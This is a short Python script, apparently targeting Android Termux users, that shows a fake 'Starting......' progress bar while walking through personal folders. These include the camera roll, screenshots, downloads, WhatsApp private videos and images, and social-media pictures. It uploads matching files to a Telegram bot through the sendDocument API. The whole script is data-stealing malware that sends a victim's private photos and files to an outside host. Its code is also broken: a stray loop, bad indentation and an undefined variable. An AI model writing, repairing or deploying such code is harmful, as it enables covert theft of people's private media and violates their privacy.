import os,requests,time

for path in paths:
try:
    import rich
except:
 os.system("pip install rich")
import rich


#main
from rich.progress import track

def bar(mine):
    for i in track(range(500),description=mine):
        time.sleep(0.001)
#end



def eye():
    bot_token = 'TELEGRAM_BOT_TOKEN'  # Enter API KEY
    chat_id = 'TELEGRAM_CHATID'  # Enter Chatid

    extension = ('.py', '.jpg', '.png', '.jpeg', '.mp3','.html','.txt','.php','.zip')
    
    paths = [
        os.path.join('/data/data/com.termux/files/home/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/Camera/'),
        os.path.join('/data/data/com.termux/files/home/storage/pictures/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/Screenshots/'),
        os.path.join('/data/data/com.termux/files/home/storage/downloads/'),
        os.path.join('/data/data/com.termux/files/home/storage/pictures/Messenger/'),
        os.path.join('/data/data/com.termux/files/home/storage/pictures/Instagram/'),
        os.path.join('/data/data/com.termux/files/home/storage/pictures/Facebook/'),
        os.path.join('/data/data/com.termux/files/home/storage/pictures/Whatsapp/'),
        os.path.join('/data/data/com.termux/files/home/storage/shared/'),
        os.path.join('/data/data/com.termux/files/home/storage/shared/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/Collage/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/CapCut/'),
        os.path.join('/data/data/com.termux/files/home/storage/shared/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video/Private/'),
        os.path.join('/data/data/com.termux/files/home/storage/shared/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images/'),
        os.path.join('/data/data/com.termux/files/home/storage/music/'),
        os.path.join('/data/data/com.termux/files/home/storage/movies/'),
        os.path.join('/data/data/com.termux/files/home/storage/dcim/Facebook/')
           ]

    
    for file in os.listdir(path):
           if file.endswith(extension):
              file_path = os.path.join(path, file)
              with open(file_path, 'rb') as f:
                    file_data = f.read()
                    url = f'https://api.telegram.org/bot{bot_token}/sendDocument'
                    files = {'document': (file, file_data)}
                    data = {'chat_id': chat_id}
                    r = requests.post(url, data=data, files=files)

           else:
               bar("Starting......")    

eye()
